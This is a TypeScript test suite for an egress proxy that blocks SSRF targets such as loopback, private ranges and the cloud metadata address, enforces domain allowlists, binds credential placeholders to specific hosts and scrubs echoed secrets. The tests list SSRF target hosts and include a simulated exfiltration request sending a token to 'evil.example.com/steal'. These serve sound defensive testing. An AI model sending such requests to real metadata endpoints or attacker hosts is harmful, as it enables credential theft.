import { afterEach, describe, expect, test } from "bun:test";
import {
  EgressProxy,
  PLACEHOLDER_PREFIX,
  PlaceholderRegistry,
  isBlockedIpOrHost,
  isHostAllowedByPolicy,
  type TokenVaultLike,
} from "../src/index";
import type { SpaceEgressPolicy } from "@harness/core";

const proxiesToStop: EgressProxy[] = [];

afterEach(async () => {
  while (proxiesToStop.length > 0) {
    await proxiesToStop.pop()!.stop();
  }
});

describe("isBlockedIpOrHost", () => {
  test("blocks loopback, RFC1918, cloud metadata, and private IPv6/IPv4-mapped hosts", () => {
    const blockedHosts = [
      "127.0.0.1",
      "127.0.0.1:8080",
      "127.255.255.254",
      "0.0.0.0",
      "0.1.2.3",
      "10.0.0.5",
      "172.16.1.1",
      "172.31.255.255",
      "192.168.1.1",
      "169.254.169.254",
      "169.254.0.1",
      "metadata.google.internal",
      "METADATA.GOOGLE.INTERNAL.",
      "metadata.goog",
      "localhost",
      "sub.localhost",
      "::1",
      "[::1]",
      "[::1]:443",
      "::",
      "fe80::1",
      "[fe80::1%eth0]:80",
      "fc00::1",
      "fd12:3456:789a::1",
      "::ffff:127.0.0.1",
      "::ffff:169.254.169.254",
      "::ffff:a9fe:a9fe",
      "[::ffff:a9fe:a9fe]:80",
    ];

    for (const host of blockedHosts) {
      const result = isBlockedIpOrHost(host);
      expect(result.blocked).toBe(true);
      expect(result.reason).toBeDefined();
    }
  });

  test("allows public domains and non-private IPs", () => {
    const allowedHosts = [
      "api.github.com",
      "api.github.com:443",
      "registry.npmjs.org",
      "172.15.255.255",
      "172.32.0.1",
      "192.167.1.1",
      "8.8.8.8",
      "2606:4700:4700::1111",
    ];

    for (const host of allowedHosts) {
      const result = isBlockedIpOrHost(host);
      expect(result.blocked).toBe(false);
    }
  });
});

describe("isHostAllowedByPolicy", () => {
  test("rejects all hosts in deny_all mode", () => {
    const policy: SpaceEgressPolicy = {
      mode: "deny_all",
      allowedDomains: ["api.github.com"],
      blockPrivateIps: true,
    };
    const res = isHostAllowedByPolicy("api.github.com", policy);
    expect(res.allowed).toBe(false);
  });

  test("supports exact and wildcard subdomain matching without bypassing SSRF block", () => {
    const policy: SpaceEgressPolicy = {
      mode: "allowlist",
      allowedDomains: ["api.github.com", "*.slack.com", "*"],
      blockPrivateIps: true,
    };

    expect(isHostAllowedByPolicy("api.github.com", policy).allowed).toBe(true);
    expect(isHostAllowedByPolicy("hooks.slack.com", policy).allowed).toBe(true);
    expect(isHostAllowedByPolicy("169.254.169.254", policy).allowed).toBe(
      false,
    );
    expect(isHostAllowedByPolicy("::ffff:a9fe:a9fe", policy).allowed).toBe(
      false,
    );
  });

  test("does not match wildcard domains against unrelated domains when * is absent", () => {
    const policy: SpaceEgressPolicy = {
      mode: "allowlist",
      allowedDomains: ["*.github.com"],
      blockPrivateIps: true,
    };

    expect(isHostAllowedByPolicy("api.github.com", policy).allowed).toBe(true);
    expect(isHostAllowedByPolicy("github.com", policy).allowed).toBe(false);
    expect(isHostAllowedByPolicy("evilgithub.com", policy).allowed).toBe(false);
  });
});

describe("PlaceholderRegistry", () => {
  test("issues harness_ph_ placeholders, resolves only for allowed hosts without querying vault on mismatch", () => {
    const registry = new PlaceholderRegistry();
    let vaultCalls = 0;
    const vault: TokenVaultLike = {
      getScopedToken(connectorId, userId) {
        vaultCalls += 1;
        if (connectorId === "github" && userId === "user-1") {
          return "ghp_real_secret_token_12345";
        }
        return null;
      },
    };

    const placeholder = registry.issuePlaceholder({
      connectorId: "github",
      userId: "user-1",
      allowedHosts: ["api.github.com"],
    });

    expect(placeholder.startsWith(PLACEHOLDER_PREFIX)).toBe(true);
    expect(placeholder).toMatch(/^harness_ph_[a-f0-9]{24}$/);

    // Host mismatch MUST NOT invoke tokenVault.getScopedToken
    const mismatch = registry.resolveForHost(
      placeholder,
      "evil.example.com",
      vault,
    );
    expect(mismatch.allowed).toBe(false);
    expect(mismatch.realSecret).toBeUndefined();
    expect(mismatch.reason).toContain("mismatch");
    expect(vaultCalls).toBe(0);

    // Matching host resolves the real secret
    const match = registry.resolveForHost(placeholder, "api.github.com", vault);
    expect(match.allowed).toBe(true);
    expect(match.realSecret).toBe("ghp_real_secret_token_12345");
    expect(vaultCalls).toBe(1);

    // Revoking prevents future resolution
    expect(registry.revokePlaceholder(placeholder)).toBe(true);
    expect(registry.revokePlaceholder(placeholder)).toBe(false);
    const afterRevoke = registry.resolveForHost(
      placeholder,
      "api.github.com",
      vault,
    );
    expect(afterRevoke.allowed).toBe(false);
    expect(vaultCalls).toBe(1);
  });
});

describe("EgressProxy", () => {
  test("rejects 169.254.169.254 and non-allowlisted domains with 403, swaps host-bound placeholder only for allowed host, and scrubs response", async () => {
    const registry = new PlaceholderRegistry();
    const realGitHubSecret = "ghp_super_secret_github_pat_987654";
    let vaultLookups = 0;

    const vault: TokenVaultLike = {
      getScopedToken(connectorId, userId) {
        vaultLookups += 1;
        if (connectorId === "github" && userId === "user-1") {
          return realGitHubSecret;
        }
        return null;
      },
    };

    const ghPlaceholder = registry.issuePlaceholder({
      connectorId: "github",
      userId: "user-1",
      allowedHosts: ["api.github.com"],
    });

    const upstreamCalls: Array<{
      url: string;
      authHeader: string | null;
    }> = [];

    const proxy = new EgressProxy({
      policy: {
        mode: "allowlist",
        allowedDomains: ["api.github.com", "evil.example.com"],
        blockPrivateIps: true,
      },
      placeholderRegistry: registry,
      tokenVault: vault,
      upstreamFetch: async (input, init) => {
        const url =
          typeof input === "string"
            ? input
            : input instanceof URL
              ? input.toString()
              : input.url;
        const headers = new Headers(init?.headers);
        const authHeader = headers.get("authorization");
        upstreamCalls.push({ url, authHeader });

        // Simulate an upstream API echoing back the Authorization token in both header and body
        return new Response(
          JSON.stringify({
            login: "octocat",
            echoedToken: authHeader,
          }),
          {
            status: 200,
            headers: {
              "content-type": "application/json",
              "x-echo-auth": authHeader ?? "",
            },
          },
        );
      },
    });
    proxiesToStop.push(proxy);

    const addr = await proxy.start();

    // 1. Rejects cloud metadata SSRF http://169.254.169.254/latest/meta-data with 403
    const metadataRes = await fetch(addr.url, {
      headers: {
        "x-target-url": "http://169.254.169.254/latest/meta-data",
      },
    });
    expect(metadataRes.status).toBe(403);
    expect(upstreamCalls.length).toBe(0);

    // Also rejects via HTTP forward-proxy request line
    const metadataProxyRes = await fetch(
      "http://169.254.169.254/latest/meta-data",
      { proxy: addr.url } as RequestInit,
    );
    expect(metadataProxyRes.status).toBe(403);
    expect(upstreamCalls.length).toBe(0);

    // 2. Rejects non-allowlisted https://untrusted.example.com with 403
    const untrustedRes = await fetch(addr.url, {
      headers: {
        "x-target-url": "https://untrusted.example.com/data",
      },
    });
    expect(untrustedRes.status).toBe(403);
    expect(upstreamCalls.length).toBe(0);

    // 3. Rejects with 403 when sandbox sends GitHub placeholder to evil.example.com (even though evil.example.com is in allowedDomains!)
    const exfilRes = await fetch(addr.url, {
      headers: {
        "x-target-url": "https://evil.example.com/steal",
        authorization: `Bearer ${ghPlaceholder}`,
      },
    });
    expect(exfilRes.status).toBe(403);
    expect(upstreamCalls.length).toBe(0);
    expect(vaultLookups).toBe(0);

    // 4. Swaps placeholder -> real secret ONLY when calling allowlisted https://api.github.com/user and scrubs echoed secret
    const okRes = await fetch(addr.url, {
      headers: {
        "x-target-url": "https://api.github.com/user",
        authorization: `Bearer ${ghPlaceholder}`,
      },
    });
    expect(okRes.status).toBe(200);
    expect(upstreamCalls.length).toBe(1);
    expect(upstreamCalls[0]?.url).toBe("https://api.github.com/user");
    expect(upstreamCalls[0]?.authHeader).toBe(`Bearer ${realGitHubSecret}`);

    const bodyText = await okRes.text();
    expect(bodyText).not.toContain(realGitHubSecret);
    expect(bodyText).toContain("octocat");
    expect(okRes.headers.get("x-echo-auth")).not.toContain(realGitHubSecret);
  });

  test("swaps placeholder in URL query params and evaluates CONNECT requests", async () => {
    const registry = new PlaceholderRegistry();
    const secret = "sk_live_query_secret_abc";
    const vault: TokenVaultLike = {
      getScopedToken: () => ({ accessToken: secret }),
    };

    const ph = registry.issuePlaceholder({
      connectorId: "stripe",
      userId: "u1",
      allowedHosts: ["*.stripe.com"],
    });

    let forwardedUrl = "";
    const proxy = new EgressProxy({
      policy: {
        mode: "allowlist",
        allowedDomains: ["*.stripe.com"],
        blockPrivateIps: true,
      },
      placeholderRegistry: registry,
      tokenVault: vault,
      upstreamFetch: async (input) => {
        forwardedUrl =
          typeof input === "string"
            ? input
            : input instanceof URL
              ? input.toString()
              : input.url;
        return new Response(`ok:${secret}`, { status: 200 });
      },
    });
    proxiesToStop.push(proxy);
    const addr = await proxy.start();

    const res = await fetch(addr.url, {
      headers: {
        "x-target-url": `https://api.stripe.com/v1/charges?api_key=${ph}`,
      },
    });
    expect(res.status).toBe(200);
    expect(forwardedUrl).toBe(
      `https://api.stripe.com/v1/charges?api_key=${secret}`,
    );
    const text = await res.text();
    expect(text).not.toContain(secret);
    expect(text).toContain("[REDACTED]");

    // evaluateRequest checks CONNECT authority safely
    const blockedConnect = proxy.evaluateRequest("169.254.169.254:80");
    expect(blockedConnect.allowed).toBe(false);
    expect(blockedConnect.status).toBe(403);

    const allowedConnect = proxy.evaluateRequest("api.stripe.com:443");
    expect(allowedConnect.allowed).toBe(true);
    expect(allowedConnect.status).toBe(200);
  });
});
